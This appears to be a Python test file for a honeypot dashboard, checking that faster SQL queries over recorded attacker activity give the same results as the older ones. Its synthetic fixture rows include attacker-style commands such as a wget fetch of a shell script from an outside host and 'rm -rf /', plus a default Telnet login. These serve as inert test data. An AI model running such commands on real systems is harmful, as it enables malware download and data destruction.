"""The fast funnel, notables look-back and spotlight queries give exactly what the slow ones gave.

Each fast query reads the day once, with a cheap text test before any JSON is parsed. These tests seed
a store with a mixed day (Telnet and SSH shells, IIS NemesIIS requests, named and generic exploits,
industrial commands, AI tool calls, plain connections) plus the awkward rows: detail that is not JSON,
NULL detail, a shell that is an empty array or not an array, an empty planted-secret label, names with
LIKE wildcards, quotes and non-ASCII letters, and rows written without ASCII escaping. Then they
compare against the old queries, kept here as private references.
"""
import json
import os
import random
import tempfile
import time
import unittest
from unittest import mock

from uninvited import nemesiis, notables, screen, spotlight
from uninvited.store import Store

DAY = 86400
NOW = int(time.time()) // 60 * 60

NAMED = ["Hikvision RCE", "ThinkPHP RCE", "Caf\u00e9 RCE", "50% off_RCE", 'Quote "x" RCE', "Back\\slash RCE",
         "Gothic \U00010348 RCE"]
GENERIC = ["Unclassified Probe", "Root Fingerprint", "Malformed Request"]
CMDS = ["uname -a", "cd /tmp; wget hxxp://198.51.100.9/x.sh", "cat /proc/cpuinfo", "nproc"]


def _old_funnel(store, now=None, hours=24):
    """screen.funnel as it was: five queries, each parsing the JSON of every row of the day. Since
    stage80 a host is counted only when its address may be shown (Store.shown), as on the Visitors tab."""
    now = int(now or time.time())
    since = now - hours * 3600
    shown, hp = store.shown()
    h = f"COUNT(DISTINCT CASE WHEN {shown} THEN ip END)"
    row = store._one(
        f"SELECT COUNT(*) AS n, {h} AS h, "
        f"SUM(kind = 'attack') AS a, COUNT(DISTINCT CASE WHEN kind = 'attack' AND {shown} THEN ip END) AS ah "
        "FROM knocks WHERE ts >= ?", (*hp, *hp, since))
    ex = store._one(
        f"SELECT COUNT(*) AS n, {h} AS h FROM knocks WHERE ts >= ? AND kind = 'attack' "
        "AND json_valid(detail) AND COALESCE(json_extract(detail, '$.exploit'), '') != ''", (*hp, since))
    sh = store._one(
        "SELECT COALESCE(SUM(json_array_length(json_extract(detail, '$.shell'))), 0) AS n, "
        f"{h} AS h FROM knocks WHERE ts >= ? AND proto IN ('IIS', 'TNET', 'SSH') AND json_valid(detail) "
        "AND json_type(detail, '$.shell') = 'array' AND json_array_length(json_extract(detail, '$.shell')) > 0",
        (*hp, since))
    n = lambda r, k: int(r[k] or 0) if r is not None else 0  # noqa: E731
    steps = [
        {"key": "all", "label": "Events", "events": n(row, "n"), "hosts": n(row, "h")},
        {"key": "attack", "label": "Not a research scanner", "events": n(row, "a"), "hosts": n(row, "ah")},
        {"key": "exploit", "label": "Matched an exploit or probe rule", "events": n(ex, "n"), "hosts": n(ex, "h")},
        {"key": "shell", "label": "Ran a command on the decoy", "events": n(sh, "n"), "hosts": n(sh, "h")},
    ]
    top = store._all(
        "SELECT json_extract(detail, '$.honey_reuse.what') AS what, COUNT(*) AS n FROM knocks WHERE ts >= ? "
        "AND json_valid(detail) AND COALESCE(json_extract(detail, '$.honey_reuse.what'), '') != '' "
        "GROUP BY what ORDER BY n DESC, what LIMIT 3", (since,))
    total = store._one(
        "SELECT COUNT(*) AS n FROM knocks WHERE ts >= ? AND json_valid(detail) "
        "AND COALESCE(json_extract(detail, '$.honey_reuse.what'), '') != ''", (since,))
    return {"hours": hours, "steps": steps, "honey_reuse": n(total, "n"),
            "honey_top": [{"what": str(r["what"])[:40], "count": int(r["n"])} for r in top]}


def _old_probes(store, now):
    """The spotlight's two old probe queries: attempts and hosts in the last day, and the newest
    MAX_ROWS probes by hour."""
    protos = sorted(spotlight.intel.HTTP_PROTOS)
    marks = ",".join("?" * len(protos))
    probe = store._one(
        f"SELECT COUNT(*) AS n, COUNT(DISTINCT ip) AS h FROM knocks WHERE proto IN ({marks}) "
        "AND ts >= ? AND kind != 'research' AND "
        "CASE WHEN json_valid(detail) THEN json_extract(detail, '$.exploit') END = ?",
        (*protos, now - DAY, nemesiis.PROBE_NAME))
    hourly = [0] * spotlight.HOURLY_SPAN
    for r in store._all(
            f"SELECT ts FROM knocks WHERE proto IN ({marks}) AND ts >= ? AND kind != 'research' "
            "AND CASE WHEN json_valid(detail) THEN json_extract(detail, '$.exploit') END = ? "
            f"ORDER BY ts DESC LIMIT {spotlight.MAX_ROWS}",
            (*protos, now - spotlight.HOURLY_SPAN * 3600, nemesiis.PROBE_NAME)):
        age_h = int((now - int(r["ts"])) // 3600)
        if 0 <= age_h < spotlight.HOURLY_SPAN:
            hourly[spotlight.HOURLY_SPAN - 1 - age_h] += 1
    return {"attempts": int(probe["n"]) if probe else 0, "hosts": int(probe["h"]) if probe else 0}, hourly


def _row(rnd, ts):
    """One stored knock: (ts, proto, ip, port, username, password, lines, detail, kind)."""
    p = rnd.random()
    kind, user, pw, lines, detail = "attack", None, None, [], {}
    if p < 0.35:
        proto, ip = "TNET", f"203.0.113.{rnd.randrange(8)}"
        user, pw = "root", "xc3511"
        lines = [["username", user], ["password", pw]]
        detail = {"emulated": "linux-shell", "login": "accepted",
                  "shell": [{"cmd": rnd.choice(CMDS), "out": "ok"} for _ in range(rnd.randrange(1, 4))]}
    elif p < 0.5:
        proto, ip = "SSH", f"192.0.2.{rnd.randrange(40)}"
        user, pw = "admin", str(rnd.randrange(100))
        lines = [["username", user], ["password", pw]]
        if rnd.random() < 0.2:
            detail = {"emulated": "linux-shell", "shell": [{"cmd": "id", "out": "uid=0"}]}
    elif p < 0.62:
        proto, ip = "IIS", f"198.51.100.{rnd.randrange(12)}"
        name = rnd.choice([nemesiis.EXPLOIT_NAME, nemesiis.PROBE_NAME])
        lines = [["exploit", name], ["method", "POST"]]
        detail = {"exploit": name, "emulated": "nemesiis-vulnerable",
                  "nemesiis": {"intents": ["recon"], "features": ["dot-run"], "commands": [rnd.choice(CMDS)],
                               "assembly": f"amd64_netfx4-aspnet_webadmin_0000abcd_4.0.{rnd.randrange(3)}.0"}}
        if name == nemesiis.EXPLOIT_NAME:
            detail["shell"] = [{"cmd": "whoami", "out": "iis apppool\\x"}]
    elif p < 0.8:
        proto, ip = rnd.choice(["HTTP", "CAM", "MCP"]), f"198.18.0.{rnd.randrange(60)}"
        name = rnd.choice(NAMED) if rnd.random() < 0.4 else rnd.choice(GENERIC)
        lines = [["exploit", name], ["method", "GET"]]
        detail = {"exploit": name, "method": "GET"}
        if proto == "MCP" and rnd.random() < 0.5:
            lines.append(["tool", rnd.choice(["run_command", "read_file", "t\u00f6\u00f6l"])])
    elif p < 0.86:
        proto, ip = rnd.choice(["S7", "MODBUS"]), f"198.19.0.{rnd.randrange(20)}"
        lines = [["function", rnd.choice(["PLC Stop", "PLC Start", "Write Coil"])]] if rnd.random() < 0.8 else []
        detail = {"ics": rnd.choice(["control", "write", "read", "program"])}
    else:
        proto, ip = rnd.choice(["RDP", "SMB", "VNC"]), f"100.64.0.{rnd.randrange(80)}"
        detail = {"banner": "x"} if rnd.random() < 0.5 else {}
    if rnd.random() < 0.08:
        kind = "research"
    ascii_off = rnd.random() < 0.1          # a row written without ASCII escaping
    text = json.dumps(detail, ensure_ascii=not ascii_off)
    q = rnd.random()
    if q < 0.02:
        text = "{not json"
    elif q < 0.04:
        text = None
    elif q < 0.06:
        text = json.dumps({**detail, "shell": []})
    elif q < 0.07:
        text = json.dumps({**detail, "shell": "rm -rf /"})
    elif q < 0.08:
        text = json.dumps({**detail, "shell": {"cmd": "id"}})
    elif q < 0.09:
        text = json.dumps({**detail, "honey_reuse": {"what": "", "where": proto}})
    elif q < 0.1:
        text = json.dumps({**detail, "honey_reuse": {"what": rnd.choice(["aws key", "db pass", "ssh key", "vpn"])}})
    elif q < 0.105:
        text = json.dumps({**detail, "honey_reuse": {"where": proto}})
    elif q < 0.11:
        text = json.dumps({**detail, "exploit": ""})
    elif q < 0.115:
        text = json.dumps({**detail, "exploit": None})
    elif q < 0.12:
        text = json.dumps([1, 2, 3])
    elif q < 0.125:
        text = json.dumps("shell exploit honey_reuse")
    return (ts, proto, ip, 80, user, pw, json.dumps(lines, ensure_ascii=not ascii_off), text, kind)


def seed(path, n, span, seed_no=7, now=NOW):
    rnd = random.Random(seed_no)
    store = Store(path)
    rows = [_row(rnd, now - rnd.randrange(-120, span)) for _ in range(n)]
    with store.lock:
        store.db.executemany("INSERT INTO knocks (ts, proto, ip, port, username, password, lines, detail, kind) "
                             "VALUES (?,?,?,?,?,?,?,?,?)", rows)
        store.db.commit()
    return store


class Seeded(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.store = seed(os.path.join(cls.tmp.name, "t.db"), 6000, 9 * DAY)

    @classmethod
    def tearDownClass(cls):
        cls.store.close()
        cls.tmp.cleanup()


class FunnelTests(Seeded):
    def test_one_pass_equals_the_five_queries(self):
        for hours in (1, 6, 24, 24 * 9):
            with self.subTest(hours=hours):
                new = screen.funnel(self.store, NOW, hours)
                self.assertEqual(new, _old_funnel(self.store, NOW, hours))
        full = screen.funnel(self.store, NOW, 24 * 9)
        self.assertGreater(full["honey_reuse"], 0)
        self.assertTrue(full["honey_top"])
        self.assertTrue(all(s["events"] > 0 for s in full["steps"]))

    def test_an_empty_window_and_an_empty_store(self):
        self.assertEqual(screen.funnel(self.store, NOW + 10 * DAY, 1), _old_funnel(self.store, NOW + 10 * DAY, 1))
        with tempfile.TemporaryDirectory() as tmp:
            empty = Store(os.path.join(tmp, "e.db"))
            try:
                out = screen.funnel(empty, NOW)
                self.assertEqual(out, _old_funnel(empty, NOW))
                self.assertEqual(out["honey_top"], [])
            finally:
                empty.close()

    def test_each_awkward_detail_alone(self):
        details = [None, "{not json", "[]", '"shell"', json.dumps({"shell": []}), json.dumps({"shell": "x"}),
                   json.dumps({"shell": {"a": 1}}), json.dumps({"shell": [{"cmd": "id"}, {"cmd": "ls"}]}),
                   json.dumps({"honey_reuse": {"what": ""}}), json.dumps({"honey_reuse": {"what": "k"}}),
                   json.dumps({"honey_reuse": "flat"}), json.dumps({"exploit": ""}), json.dumps({"exploit": 0}),
                   json.dumps({"exploit": "X"}), json.dumps({"EXPLOIT": "X", "SHELL": [1]})]
        for d in details:
            for proto in ("TNET", "HTTP"):
                for kind in ("attack", "research"):
                    with self.subTest(detail=d, proto=proto, kind=kind), tempfile.TemporaryDirectory() as tmp:
                        s = Store(os.path.join(tmp, "x.db"))
                        try:
                            with s.lock:
                                s.db.execute("INSERT INTO knocks (ts, proto, ip, port, detail, kind) VALUES (?,?,?,?,?,?)",
                                             (NOW - 60, proto, "192.0.2.1", 23, d, kind))
                                s.db.commit()
                            self.assertEqual(screen.funnel(s, NOW), _old_funnel(s, NOW))
                        finally:
                            s.close()


class NotablesTests(Seeded):
    def paged(self, hours, now, store=None):
        """The look-back as it was: every candidate of the week parsed, page by page."""
        with mock.patch.object(notables, "_seen_before_once", return_value=None):
            return notables.notables(store or self.store, hours, now)

    def test_one_pass_look_back_equals_the_paged_one(self):
        for page in (notables.LOOKBACK_ONCE_PAGE, 7):
            for hours in (1, 3, 12, 24):
                for back in (0, DAY // 2, 2 * DAY):
                    with self.subTest(page=page, hours=hours, back=back), \
                            mock.patch.object(notables, "LOOKBACK_ONCE_PAGE", page):
                        now = NOW - back
                        self.assertEqual(notables.notables(self.store, hours, now), self.paged(hours, now))

    def test_every_item_agrees_and_the_one_pass_reader_is_used(self):
        with mock.patch.object(notables, "MAX_ITEMS", 1000):
            new = notables.notables(self.store, 24, NOW)
            self.assertEqual(new, self.paged(24, NOW))
        self.assertGreater(len([i for i in new if i["tag"] == "ACTIVE NOW"]), 10)
        calls = []
        real = notables._seen_before_once
        with mock.patch.object(notables, "_seen_before_once", side_effect=lambda *a: calls.append(1) or real(*a)):
            notables.notables(self.store, 24, NOW)
        self.assertEqual(calls, [1])

    def test_rows_that_share_a_second_are_paged_without_loss(self):
        with tempfile.TemporaryDirectory() as tmp:
            s = Store(os.path.join(tmp, "n.db"))
            try:
                rows = [(NOW - 600, "HTTP", "192.0.2.1", 80, json.dumps([["exploit", "Tie RCE"]]), "{}", "attack")]
                rows += [(NOW - 2 * DAY - (i % 3), "HTTP", f"192.0.2.{i % 200}", 80,
                          json.dumps([["exploit", "Tie RCE" if i == 40 else f"Other {i}"]]), "{}", "attack") for i in range(50)]
                with s.lock:
                    s.db.executemany("INSERT INTO knocks (ts, proto, ip, port, lines, detail, kind) VALUES (?,?,?,?,?,?,?)", rows)
                    s.db.commit()
                for page in (1, 2, 7, 49, 50, 51):
                    with self.subTest(page=page), mock.patch.object(notables, "LOOKBACK_ONCE_PAGE", page):
                        new = notables.notables(s, 1, NOW)
                        self.assertEqual(new, self.paged(1, NOW, s))
                        self.assertEqual([i["tag"] for i in new], ["ACTIVE NOW"])
            finally:
                s.close()

    def test_new_names_are_first_this_week_in_both(self):
        with tempfile.TemporaryDirectory() as tmp:
            s = Store(os.path.join(tmp, "n.db"))
            try:
                rows = [(NOW - 3 * DAY, "HTTP", "192.0.2.1", 80, json.dumps([["exploit", "Old RCE"]]), "{}", "attack"),
                        (NOW - 300, "HTTP", "192.0.2.2", 80, json.dumps([["exploit", "Old RCE"]]), "{}", "attack"),
                        (NOW - 200, "HTTP", "192.0.2.3", 80, json.dumps([["exploit", "Caf\u00e9 RCE"]], ensure_ascii=False), "{}", "attack"),
                        (NOW - 2 * DAY, "HTTP", "192.0.2.3", 80, json.dumps([["exploit", "Caf\u00e9 RCE"]]), "{}", "attack"),
                        (NOW - 100, "S7", "192.0.2.4", 102, "[]", json.dumps({"ics": "control"}), "attack"),
                        (NOW - 4 * DAY, "S7", "192.0.2.4", 102, json.dumps([["function", "PLC Stop"]]), json.dumps({"ics": "control"}), "attack"),
                        (NOW - 3 * DAY, "S7", "192.0.2.4", 102, "[]", json.dumps({"ics": "control"}), "research"),
                        (NOW - 90, "MCP", "192.0.2.5", 80, json.dumps([["tool", "50%_x"]]), "{}", "attack"),
                        (NOW - 5 * DAY, "MCP", "192.0.2.5", 80, json.dumps([["tool", "50%_xy"]]), "{}", "attack"),
                        (NOW - 80, "MODBUS", "192.0.2.6", 502, "[]", json.dumps({"ics": "write"}), "attack"),
                        (NOW - 6 * DAY, "MODBUS", "192.0.2.6", 502, "[]", '{"ics": "write", "x": ', "attack"),
                        (NOW - 70, "HTTP", "192.0.2.7", 80, json.dumps([["exploit", "Late RCE"]]), "{}", "attack"),
                        (NOW - 6 * DAY, "HTTP", "192.0.2.7", 80, "not json", "{}", "attack"),
                        (NOW - 5 * DAY, "HTTP", "192.0.2.7", 80, None, None, "attack")]
                with s.lock:
                    s.db.executemany("INSERT INTO knocks (ts, proto, ip, port, lines, detail, kind) VALUES (?,?,?,?,?,?,?)", rows)
                    s.db.commit()
                new = notables.notables(s, 1, NOW)
                self.assertEqual(new, self.paged(1, NOW, s))
                by = {i["title"]: i["tag"] for i in new}
                self.assertEqual(by["Old RCE"], "ACTIVE NOW")
                self.assertEqual(by["Caf\u00e9 RCE"], "ACTIVE NOW")
                self.assertEqual(by["AI tool call: 50%_x"], "FIRST THIS WEEK")
                self.assertEqual(by["Late RCE"], "FIRST THIS WEEK")
                # the week before had a control command with a named function (a different signature),
                # and the one without was a research scanner's
                self.assertEqual(by["a control command sent to the Siemens S7 decoy"], "FIRST THIS WEEK")
                self.assertEqual(by["a write sent to the Modbus decoy"], "FIRST THIS WEEK")   # the old one was not JSON
            finally:
                s.close()

    def test_past_the_cap_the_paged_reader_decides(self):
        for cap in (5, 1000, 10 ** 6):
            for page in (3, 20000):
                with self.subTest(cap=cap, page=page), mock.patch.object(notables, "LOOKBACK_CAP", cap), \
                        mock.patch.object(notables, "LOOKBACK_PAGE", 5), mock.patch.object(notables, "LOOKBACK_ONCE_PAGE", page):
                    self.assertEqual(notables.notables(self.store, 24, NOW), self.paged(24, NOW))
        with mock.patch.object(notables, "LOOKBACK_CAP", 5):
            wanted = {("exploit", "Hikvision RCE"): {"days": set()}}
            self.assertIsNone(notables._seen_before_once(self.store, NOW - DAY, wanted))
            self.assertEqual(wanted[("exploit", "Hikvision RCE")]["days"], set())     # untouched when it gives up

    def test_the_look_back_reads_the_partial_index(self):
        con = self.store.db
        index = con.execute("SELECT sql FROM sqlite_master WHERE name = 'idx_knocks_notable'").fetchone()
        self.assertIsNotNone(index)
        self.assertIn(notables.CANDIDATE, index["sql"])
        plan = lambda sql, *p: " ".join(r[3] for r in con.execute("EXPLAIN QUERY PLAN " + sql, p))  # noqa: E731
        c = notables.CANDIDATE
        self.assertIn("idx_knocks_notable", plan(
            f"SELECT id FROM knocks WHERE ts >= ? AND ts < ? AND {c} AND ts <= ? AND (ts, id) < (?, ?) "
            "ORDER BY ts DESC, id DESC LIMIT 5", 1, 2, 2, 2, 0))
        self.assertNotIn("TEMP B-TREE", plan(
            f"SELECT id FROM knocks WHERE ts >= ? AND ts < ? AND {c} AND ts <= ? AND (ts, id) < (?, ?) "
            "ORDER BY ts DESC, id DESC LIMIT 5", 1, 2, 2, 2, 0))
        self.assertIn("PRIMARY KEY", plan(
            f"SELECT id FROM knocks NOT INDEXED WHERE ts >= ? AND ts < ? AND {c} AND id < ? ORDER BY id DESC LIMIT 5", 1, 2, 3))


class SpotlightTests(Seeded):
    SPOT = spotlight.settings({"name": "NemesIIS", "exploits": [nemesiis.EXPLOIT_NAME, "Caf\u00e9 RCE", "50% off_RCE"],
                               "disclosed": time.strftime("%Y-%m-%d", time.gmtime(NOW - 8 * DAY))})

    def old_build(self, now):
        with mock.patch.object(spotlight, "_spelled", return_value=("1", [])):
            return spotlight.build(self.store, self.SPOT, ["IIS"], now)

    def test_build_equals_the_old_queries(self):
        for cap in (spotlight.MAX_ROWS, 40):
            for back in (0, DAY, 3 * DAY):
                with self.subTest(cap=cap, back=back), mock.patch.object(spotlight, "MAX_ROWS", cap):
                    now = NOW - back
                    new = spotlight.build(self.store, self.SPOT, ["IIS"], now)
                    old = self.old_build(now)
                    probes, hourly = _old_probes(self.store, now)
                    self.assertEqual(new["probes_24h"], probes)
                    self.assertEqual(new["probe_hourly"], hourly)
                    self.assertEqual({k: v for k, v in new.items() if k not in ("probes_24h", "probe_hourly")},
                                     {k: v for k, v in old.items() if k not in ("probes_24h", "probe_hourly")})
                    self.assertGreater(new["attempts"], 0)
                    self.assertGreater(new["probes_24h"]["attempts"], 0)

    def test_the_text_test_never_drops_a_match(self):
        spelled = spotlight._spelled(["a\u00e9", "plain", "plain"])[1]
        self.assertEqual(spelled, ['"a\\u00e9"', '"a\u00e9"', '"plain"'])
        protos = sorted(spotlight.intel.HTTP_PROTOS)
        for name in self.SPOT["exploits"] + [nemesiis.PROBE_NAME]:
            where, params = spotlight._spelled([name])
            q = (f"FROM knocks WHERE proto IN ({','.join('?' * len(protos))}) AND "
                 "CASE WHEN json_valid(detail) THEN json_extract(detail, '$.exploit') END = ?")
            every = self.store._one("SELECT COUNT(*) AS n " + q, (*protos, name))["n"]
            kept = self.store._one(f"SELECT COUNT(*) AS n {q} AND {where}", (*protos, name, *params))["n"]
            self.assertEqual(kept, every, name)


if __name__ == "__main__":
    unittest.main()


class ShownRulePlanTests(unittest.TestCase):
    """Store.shown must not change how SQLite reads the knocks table. Written as a dozen LIKE tests it
    sent the newest-rows reads through the ip index and a full sort (2 to 9 s on 3M rows, rebuilt every
    15 s: stage80 ran both cores of the server). As "not one of the unshown senders" it does not."""

    def setUp(self):
        d = tempfile.mkdtemp()
        self.store = Store(os.path.join(d, "plan.db"))
        self.addCleanup(self.store.close)
        self.store.set_hidden(["151.101.77.45"])

    def plan(self, sql, params):
        con = self.store._reader() or self.store.db
        return " | ".join(r[3] for r in con.execute("EXPLAIN QUERY PLAN " + sql, params))

    def test_the_newest_rows_are_read_in_id_order_without_a_sort(self):
        shown, hp = self.store.shown()
        sql = self.store.FEED_COLS.replace("FROM knocks ", self.store._newest_from(None)) + \
            f"WHERE {shown} ORDER BY id DESC LIMIT ?"
        plan = self.plan(sql, (*hp, 100))
        self.assertNotIn("idx_knocks_ip", plan)
        self.assertNotIn("TEMP B-TREE FOR ORDER BY", plan)

    def test_a_time_window_still_uses_the_time_index(self):
        shown, hp = self.store.shown()
        plan = self.plan(f"SELECT COUNT(*) FROM knocks WHERE ts >= ? AND ts < ? AND {shown}", (0, 1, *hp))
        self.assertIn("idx_knocks_ts", plan)
        self.assertNotIn("idx_knocks_ip", plan)

    def test_the_rule_is_the_same_as_written_out(self):
        from uninvited.core import Knock
        for ip in ("151.101.77.45", "151.101.77.9", "10.66.0.2", "192.168.1.5", "45.33.32.11"):
            self.store.record(Knock(proto="SSH", ip=ip, port=22, ts=int(time.time()), username="root",
                                    password="x"))
        shown, hp = self.store.shown()
        rule, rp = self.store.shown_rule()
        a = {r["ip"] for r in self.store._all(f"SELECT ip FROM knocks WHERE {shown}", hp)}
        b = {r["ip"] for r in self.store._all(f"SELECT ip FROM knocks WHERE {rule}", rp)}
        self.assertEqual(a, b)
        self.assertEqual(a, {"45.33.32.11"})


class PrivateActorsTriggerTests(unittest.TestCase):
    """Store.shown reads private senders from private_actors, which a trigger on actors keeps. A sender
    written by any other connection (a backfill tool) must be left out at once, with no cache to miss it."""

    def test_a_private_sender_from_another_writer_is_never_shown(self):
        import sqlite3
        from uninvited.core import Knock
        d = tempfile.mkdtemp()
        path = os.path.join(d, "trig.db")
        store = Store(path)
        self.addCleanup(store.close)
        store.set_hidden(["151.101.77.45"])
        now = int(time.time())
        for ip in ("45.33.32.11", "151.101.77.9"):
            store.record(Knock(proto="SSH", ip=ip, port=22, ts=now, username="root", password="x"))
        shown, hp = store.shown()
        store._all(f"SELECT ip FROM knocks WHERE {shown}", hp)          # a reader that has run a query
        other = sqlite3.connect(path)
        self.addCleanup(other.close)
        other.execute("INSERT INTO actors(ip, hits) VALUES ('192.168.5.5', 1)")
        other.execute("INSERT INTO knocks(ts, proto, ip, port) VALUES (?, 'SSH', '192.168.5.5', 22)", (now,))
        other.commit()
        shown, hp = store.shown()
        got = {r["ip"] for r in store._all(f"SELECT DISTINCT ip FROM knocks WHERE {shown}", hp)}
        self.assertEqual(got, {"45.33.32.11"})

    def test_there_is_one_private_actors_trigger(self):
        d = tempfile.mkdtemp()
        path = os.path.join(d, "rule.db")
        Store(path).close()
        import sqlite3
        con = sqlite3.connect(path)
        names = [r[0] for r in con.execute("SELECT name FROM sqlite_master WHERE type='trigger'")]
        con.close()
        self.assertEqual(len([n for n in names if n.startswith("actors_private_")]), 1)
